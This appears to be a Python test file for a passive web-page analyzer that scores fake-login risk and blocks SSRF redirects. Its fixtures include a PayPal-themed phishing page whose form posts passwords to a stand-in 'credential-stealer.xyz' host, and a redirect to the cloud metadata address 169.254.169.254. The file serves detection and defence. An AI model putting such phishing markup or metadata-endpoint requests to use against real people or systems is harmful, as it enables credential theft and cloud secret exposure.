"""Tests for passive website fake-login, suspicious form, hidden DOM, and SSRF fetch guards."""

import socket

import pytest

from app.page_analyzer import analyze_html_indicators, fetch_page_with_safe_redirects
from app.ssrf_guard import SSRFBlockedError


def test_detects_fake_login_and_cross_domain_form():
    phishing_html = """
    <html>
      <head>
        <title>PayPal Security Alert - Verify Your Account</title>
        <meta http-equiv="refresh" content="4;url=https://next.example/" />
      </head>
      <body>
        <h1>Urgent Action Required: Verify Your Account</h1>
        <form action="http://credential-stealer.xyz/collect" method="POST">
          <input type="hidden" name="session" value="99" />
          <input type="password" name="password" />
        </form>
        <iframe src="https://tracker.xyz/px" width="0" height="0"></iframe>
        <script>window.location = "https://other.xyz";</script>
      </body>
    </html>
    """
    res = analyze_html_indicators(phishing_html, final_host="paypal-login.xyz", https_final=False)
    assert res["password_inputs"] == 1
    assert res["hidden_inputs"] == 1
    assert res["hidden_iframes"] == 1
    assert res["meta_refresh"] is True
    assert res["js_redirect_hint"] is True
    assert "credential-stealer.xyz" in res["cross_domain_form_actions"]
    assert res["fake_login_likelihood"] >= 80
    assert any("external domain" in item.lower() for item in res["indicators"])


def test_benign_https_page_scores_zero_fake_login_risk():
    safe_html = """
    <html>
      <head><title>Wikipedia Search</title></head>
      <body>
        <form action="/wiki/Special:Search" method="GET">
          <input type="text" name="search" />
        </form>
      </body>
    </html>
    """
    res = analyze_html_indicators(safe_html, final_host="wikipedia.org", https_final=True)
    assert res["password_inputs"] == 0
    assert res["fake_login_likelihood"] == 0
    assert res["indicators"] == []


def test_page_fetch_blocks_redirect_to_internal_metadata():
    def fake_dns(host, port, type=socket.SOCK_STREAM):
        if host == "public-redir.example":
            return [(socket.AF_INET, socket.SOCK_STREAM, 6, "", ("93.184.216.34", port))]
        return [(socket.AF_INET, socket.SOCK_STREAM, 6, "", ("169.254.169.254", port))]

    def fake_fetcher(target):
        if target.host == "public-redir.example":
            return 302, {"location": "http://169.254.169.254/latest/meta-data/"}, b""
        raise AssertionError("Fetcher should never reach internal metadata IP")

    with pytest.raises(SSRFBlockedError):
        fetch_page_with_safe_redirects(
            "https://public-redir.example/",
            fetcher=fake_fetcher,
            resolver=fake_dns,
        )
